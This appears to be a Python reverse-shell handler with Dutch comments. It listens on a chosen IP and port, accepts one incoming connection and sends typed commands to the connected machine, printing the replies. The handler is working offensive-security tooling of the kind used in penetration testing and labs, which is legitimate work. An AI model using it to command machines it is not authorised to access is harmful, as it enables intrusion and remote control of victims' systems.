import argparse
import socket
import sys

class shell:
    """
    Een eenvoudige shell om te luisteren naar een externe verbinding.
    """

    def __init__(self, host, port):
        self.host = host
        self.port = port
        self.master = socket.socket(socket.AF_INET, socket.SOCK_STREAM)

        try:
            print(f"[*] Starting shell listener on {self.host}:{self.port}...")
            # De bind() methode wordt nu correct aangeroepen op het master socket object
            self.master.bind((self.host, self.port))
            self.master.listen(1)
            print("[+] Listening for incoming connections...")
            self.slave, address = self.master.accept()
            print(f"[+] Connection established with {address[0]}:{address[1]}")
        except socket.error as e:
            print(f"[!] Socket error: {e}")
            sys.exit(1)

    def interactive_shell(self):
        """
        Verwerkt de interactieve command-line-loop.
        """
        while True:
            try:
                command = input(f"> ").strip()
                if not command:
                    continue

                self.slave.send(command.encode())

                if command.lower() == "exit":
                    print("[*] Exiting shell.")
                    break

                response = self.slave.recv(4096).decode('utf-8', 'ignore')
                print(response)

            except KeyboardInterrupt:
                print("\n[*] User interrupted. Exiting shell.")
                self.slave.send(b"exit")
                break
            except (socket.error, ConnectionResetError) as e:
                print(f"[!] Connection lost: {e}")
                break
            except Exception as e:
                print(f"[!] An unexpected error occurred: {e}")

        self.slave.close()
        self.master.close()

def main():
    """
    Hoofdfunctie om argumenten te parseren en de shell te starten.
    """
    parser = argparse.ArgumentParser(
        description="Een tool die luistert naar een externe shell"
    )
    parser.add_argument('-ip', '--ip',
                        type=str,
                        required=True,
                        help="Hostadres waarop de shell moet luisteren"
                        )
    parser.add_argument('-p', '--port',
                        type=int,
                        required=True,
                        help="Poortnummer waarop de shell moet luisteren")

    args = parser.parse_args()

    # De shell klasse wordt nu correct geïnstantieerd en de interactieve shell wordt gestart.
    shell_instance = shell(args.ip, args.port)
    shell_instance.interactive_shell()


if __name__ == "__main__":
    main()
